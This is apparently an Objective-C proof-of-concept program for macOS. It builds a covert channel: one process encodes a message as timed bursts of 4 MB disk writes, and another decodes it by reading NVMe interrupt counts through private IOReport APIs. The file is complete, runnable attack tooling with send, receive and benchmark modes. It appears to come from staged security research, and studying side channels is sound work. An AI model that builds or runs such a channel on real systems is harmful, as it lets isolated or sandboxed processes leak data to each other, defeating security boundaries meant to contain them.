/*
 * ioreport_covert_channel.m — IOReport Covert Channel PoC
 *
 * Sender modulates NVMe I/O (ans interrupts) to encode bits.
 * Receiver reads IOReport interrupt deltas to decode.
 *
 * Phase 24.3
 *
 * Usage:
 *   ./ioreport_covert_channel send "HELLO"    — sender (generates I/O patterns)
 *   ./ioreport_covert_channel recv             — receiver (reads IOReport)
 *   ./ioreport_covert_channel bench            — benchmark channel capacity
 *
 * Build: clang -o ioreport_covert_channel ioreport_covert_channel.m -framework Foundation -framework IOKit -lobjc -fobjc-arc -arch arm64
 */

#import <Foundation/Foundation.h>
#include <IOKit/IOKitLib.h>
#include <dlfcn.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/time.h>
#include <mach/mach_time.h>

/* ---- IOReport API (link with -lIOReport) ---- */
extern CFDictionaryRef IOReportCopyChannelsInGroup(CFStringRef, CFStringRef, uint64_t, uint64_t, uint64_t);
extern void *IOReportCreateSubscription(void *, CFMutableDictionaryRef, CFMutableDictionaryRef *, uint64_t, void *);
extern CFDictionaryRef IOReportCreateSamples(void *, CFMutableDictionaryRef, void *);
extern CFDictionaryRef IOReportCreateSamplesDelta(CFDictionaryRef, CFDictionaryRef, void *);
extern int IOReportIterate(CFDictionaryRef, int (^)(CFDictionaryRef));
extern CFStringRef IOReportChannelGetChannelName(CFDictionaryRef);
extern int64_t IOReportSimpleGetIntegerValue(CFDictionaryRef, int);

typedef struct {
    void *sub;
    CFMutableDictionaryRef channels;
} IOReportSub;

static IOReportSub createSub(const char *group) {
    IOReportSub s = {0};
    CFStringRef g = CFStringCreateWithCString(NULL, group, kCFStringEncodingUTF8);
    CFDictionaryRef ch = IOReportCopyChannelsInGroup(g, NULL, 0, 0, 0);
    CFRelease(g);
    if (!ch) return s;
    s.channels = CFDictionaryCreateMutableCopy(NULL, 0, ch);
    CFMutableDictionaryRef sample = NULL;
    s.sub = IOReportCreateSubscription(NULL, s.channels, &sample, 0, NULL);
    CFRelease(ch);
    return s;
}

static CFDictionaryRef takeSample(IOReportSub *s) {
    return IOReportCreateSamples(s->sub, s->channels, NULL);
}

/* ---- Channel parameters ---- */
#define BIT_DURATION_MS     200     /* ms per bit */
#define SYNC_PATTERN        0xAA    /* sync byte: 10101010 */
#define IO_BURST_SIZE       (4*1024*1024) /* 4MB I/O per '1' bit */
#define THRESHOLD_DELTA     5       /* min interrupt delta for '1' */

/* ---- Sender: modulate NVMe I/O ---- */
static void sendBits(const uint8_t *data, int nbytes) {
    printf("[SEND] Sending %d bytes (%d bits)\n", nbytes, nbytes * 8);

    /* Create temp file for I/O */
    char tmppath[] = "/tmp/ioreport_cc_XXXXXX";
    int fd = mkstemp(tmppath);
    if (fd < 0) { perror("mkstemp"); return; }
    unlink(tmppath); /* delete on close */

    uint8_t *buf = malloc(IO_BURST_SIZE);
    if (!buf) { close(fd); return; }
    arc4random_buf(buf, IO_BURST_SIZE); /* incompressible data */

    /* Send sync pattern first */
    printf("[SEND] Sync pattern: 0x%02X\n", SYNC_PATTERN);
    for (int bit = 7; bit >= 0; bit--) {
        int val = (SYNC_PATTERN >> bit) & 1;
        if (val) {
            /* Burst write for '1' */
            lseek(fd, 0, SEEK_SET);
            write(fd, buf, IO_BURST_SIZE);
            fsync(fd);
        }
        usleep(BIT_DURATION_MS * 1000);
    }

    /* Send data */
    for (int i = 0; i < nbytes; i++) {
        printf("[SEND] Byte %d: 0x%02X '%c'\n", i, data[i],
               (data[i] >= 0x20 && data[i] < 0x7f) ? data[i] : '.');
        for (int bit = 7; bit >= 0; bit--) {
            int val = (data[i] >> bit) & 1;
            if (val) {
                lseek(fd, 0, SEEK_SET);
                write(fd, buf, IO_BURST_SIZE);
                fsync(fd);
            }
            usleep(BIT_DURATION_MS * 1000);
        }
    }

    printf("[SEND] Complete. Sent %d bits in %.1f seconds\n",
           (nbytes + 1) * 8, (nbytes + 1) * 8 * BIT_DURATION_MS / 1000.0);

    free(buf);
    close(fd);
}

/* ---- Get total interrupt delta from IOReport delta sample ---- */
static int getChannelDelta(CFDictionaryRef delta, const char *prefix) {
    __block int total = 0;
    CFStringRef pfx = CFStringCreateWithCString(NULL, prefix, kCFStringEncodingUTF8);
    IOReportIterate(delta, ^int(CFDictionaryRef ch) {
        CFStringRef name = IOReportChannelGetChannelName(ch);
        if (name && CFStringHasPrefix(name, pfx)) {
            total += (int)IOReportSimpleGetIntegerValue(ch, 0);
        }
        return 0;
    });
    CFRelease(pfx);
    return total;
}

/* Get sum of ALL interrupt deltas (more sensitive than single channel) */
static int getTotalDelta(CFDictionaryRef delta) {
    __block int total = 0;
    IOReportIterate(delta, ^int(CFDictionaryRef ch) {
        int64_t val = IOReportSimpleGetIntegerValue(ch, 0);
        if (val > 0) total += (int)val;
        return 0;
    });
    return total;
}

/* ---- Receiver: decode IOReport deltas ---- */
static void receiveBits(int duration_sec) {
    IOReportSub intr = createSub("Interrupt Statistics (by index)");
    if (!intr.sub) { printf("[-] Failed to subscribe\n"); return; }

    printf("[RECV] Listening for IOReport NVMe interrupt deltas...\n");
    printf("[RECV] Bit duration: %d ms, threshold: %d interrupts\n",
           BIT_DURATION_MS, THRESHOLD_DELTA);

    CFDictionaryRef prev = takeSample(&intr);
    if (!prev) { printf("[-] Failed to sample\n"); return; }

    int maxBits = duration_sec * 1000 / BIT_DURATION_MS;
    uint8_t *bits = calloc(maxBits, 1);
    int *deltas = calloc(maxBits, sizeof(int));
    int nBits = 0;

    for (int slot = 0; slot < maxBits; slot++) {
        usleep(BIT_DURATION_MS * 1000);

        CFDictionaryRef curr = takeSample(&intr);
        if (!curr) continue;

        CFDictionaryRef delta = IOReportCreateSamplesDelta(prev, curr, NULL);
        int totalDelta = delta ? getTotalDelta(delta) : 0;
        if (delta) CFRelease(delta);

        bits[nBits] = (totalDelta >= THRESHOLD_DELTA) ? 1 : 0;
        deltas[nBits] = totalDelta;
        nBits++;

        if (nBits % 8 == 0) {
            uint8_t byte = 0;
            for (int b = 0; b < 8; b++) byte = (byte << 1) | bits[nBits - 8 + b];
            printf("[RECV] Byte: 0x%02X '%c'  (deltas:", byte,
                   (byte >= 0x20 && byte < 0x7f) ? byte : '.');
            for (int b = 0; b < 8; b++) printf(" %d", deltas[nBits - 8 + b]);
            printf(")\n");
        }

        CFRelease(prev);
        prev = curr;
    }

    printf("\n[RECV] Raw bits (%d):", nBits);
    for (int i = 0; i < nBits; i++) {
        if (i % 8 == 0) printf(" ");
        printf("%d", bits[i]);
    }
    printf("\n[RECV] Decoded: ");
    for (int i = 0; i + 7 < nBits; i += 8) {
        uint8_t byte = 0;
        for (int b = 0; b < 8; b++) byte = (byte << 1) | bits[i + b];
        if (byte >= 0x20 && byte < 0x7f) printf("%c", byte);
        else printf("[%02X]", byte);
    }
    printf("\n");

    free(bits); free(deltas);
    CFRelease(prev);
}

/* ---- Benchmark: measure channel capacity ---- */
static void benchmarkChannel(void) {
    IOReportSub intr = createSub("Interrupt Statistics (by index)");
    if (!intr.sub) { printf("[-] Failed to subscribe\n"); return; }

    printf("[BENCH] Measuring IOReport NVMe interrupt sensitivity...\n");

    /* Idle baseline */
    printf("[BENCH] Phase 1: Idle baseline (5 samples at %d ms)...\n", BIT_DURATION_MS);
    CFDictionaryRef prev = takeSample(&intr);

    for (int s = 0; s < 5; s++) {
        usleep(BIT_DURATION_MS * 1000);
        CFDictionaryRef curr = takeSample(&intr);
        CFDictionaryRef delta = IOReportCreateSamplesDelta(prev, curr, NULL);
        int d = delta ? getTotalDelta(delta) : -1;
        printf("  Idle %d: total interrupt delta = %d\n", s, d);
        if (delta) CFRelease(delta);
        CFRelease(prev);
        prev = curr;
    }

    /* Active I/O */
    printf("[BENCH] Phase 2: Active I/O (5 samples, %dMB writes)...\n",
           IO_BURST_SIZE / (1024*1024));

    char tmppath[] = "/tmp/ioreport_bench_XXXXXX";
    int fd = mkstemp(tmppath);
    unlink(tmppath);
    uint8_t *buf = malloc(IO_BURST_SIZE);
    arc4random_buf(buf, IO_BURST_SIZE);

    for (int s = 0; s < 5; s++) {
        lseek(fd, 0, SEEK_SET);
        write(fd, buf, IO_BURST_SIZE);
        fsync(fd);

        usleep(BIT_DURATION_MS * 1000);
        CFDictionaryRef curr = takeSample(&intr);
        CFDictionaryRef delta = IOReportCreateSamplesDelta(prev, curr, NULL);
        int d = delta ? getTotalDelta(delta) : -1;
        printf("  Active %d: total interrupt delta = %d\n", s, d);
        if (delta) CFRelease(delta);
        CFRelease(prev);
        prev = curr;
    }

    free(buf);
    close(fd);

    printf("\n[BENCH] Theoretical channel: %d bps at %d ms/bit\n",
           1000 / BIT_DURATION_MS, BIT_DURATION_MS);

    CFRelease(prev);
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("IOReport Covert Channel PoC — Phase 24.3\n");
        printf("PID: %d  UID: %d\n\n", getpid(), getuid());

        if (argc < 2) {
            printf("Usage:\n");
            printf("  %s send <message>   — send message via NVMe I/O modulation\n", argv[0]);
            printf("  %s recv [seconds]   — receive via IOReport monitoring\n", argv[0]);
            printf("  %s bench            — benchmark channel capacity\n", argv[0]);
            return 1;
        }

        if (strcmp(argv[1], "send") == 0) {
            const char *msg = (argc > 2) ? argv[2] : "HI";
            sendBits((const uint8_t*)msg, (int)strlen(msg));
        } else if (strcmp(argv[1], "recv") == 0) {
            int duration = (argc > 2) ? atoi(argv[2]) : 10;
            receiveBits(duration);
        } else if (strcmp(argv[1], "bench") == 0) {
            benchmarkChannel();
        } else {
            printf("Unknown command: %s\n", argv[1]);
        }

        printf("\n=== Complete ===\n");
    }
    return 0;
}
